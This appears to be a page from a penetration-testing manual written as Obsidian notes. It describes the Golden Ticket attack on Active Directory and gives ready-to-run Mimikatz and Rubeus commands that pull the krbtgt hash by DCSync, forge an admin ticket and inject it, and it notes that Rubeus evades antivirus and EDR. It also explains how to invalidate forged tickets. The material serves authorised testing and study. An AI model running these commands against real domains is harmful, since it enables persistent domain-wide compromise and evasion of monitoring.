# 🪙 Golden Ticket (TGT Forgery)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have the domain's `krbtgt` NTLM hash or AES key (from DCSync or NTDS) and want persistent, domain-wide admin that survives password resets of the account you compromised.
>
> **FLOW:** GET krbtgt HASH → GET DOMAIN SID → FORGE TGT (RID 500 / groups 512,519) → INJECT (`/ptt`) → ACCESS ANY SERVICE
>
> **PRIMARY CHECKS:** `lsadump::dcsync /user:krbtgt` · domain SID · `kerberos::golden` / `Rubeus golden`
>
> **GOAL:** Forge a Ticket Granting Ticket as any user with Domain/Enterprise Admin group membership, granting access to every service in the domain without the KDC ever validating the account.

---

> [!CHECK] **Golden Ticket (TGT Forgery)**
> - [ ] Forge a Kerberos Ticket Granting Ticket (TGT) to gain persistent, domain-wide administrative access, even if the original compromised account is disabled.
> 
> > [!DANGER] Critical Requirement & Invalidation Rule
> > - **Requirement**: Requires the `krbtgt` account NTLM hash or AES key (obtained via DCSync or NTDS extraction).
> > - **Invalidation**: Changing the `krbtgt` password **twice** is required to fully invalidate existing Golden Tickets. The first change keeps the old hash as "previous" to prevent replication issues; the second change purges it entirely.
> 
> > [!EXAMPLE] Mimikatz Execution
> > ```powershell
> > # 1. Extract the krbtgt hash via DCSync (requires DA or equivalent privileges)
> > lsadump::dcsync /user:inlanefreight\krbtgt /domain:inlanefreight.local
> > 
> > # 2. Forge a TGT for a fake user with Domain Admin (512) and Enterprise Admin (519) RIDs, and inject it into memory (/ptt)
> > kerberos::golden /user:FakeAdmin /domain:inlanefreight.local /sid:S-1-5-21-3842939050-3880317879-2865463114 /krbtgt:9d765b482771505cbe97411065964d5f /id:500 /groups:512,519 /ptt
> > ```
> 
> > [!SUCCESS] Rubeus Alternative (Modern & Evasive)
> > ```powershell
> > # Forge and inject a Golden Ticket using Rubeus (often bypasses basic AV/EDR better than Mimikatz)
> > Rubeus.exe golden /user:FakeAdmin /domain:inlanefreight.local /sid:S-1-5-21-3842939050-3880317879-2865463114 /rc4:9d765b482771505cbe97411065964d5f /userid:500 /groups:512,519 /ptt
> > ```

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🏰 12_NTDS]] · [[🔄 20_DCSync]] · [[🥈 Silver Ticket]]
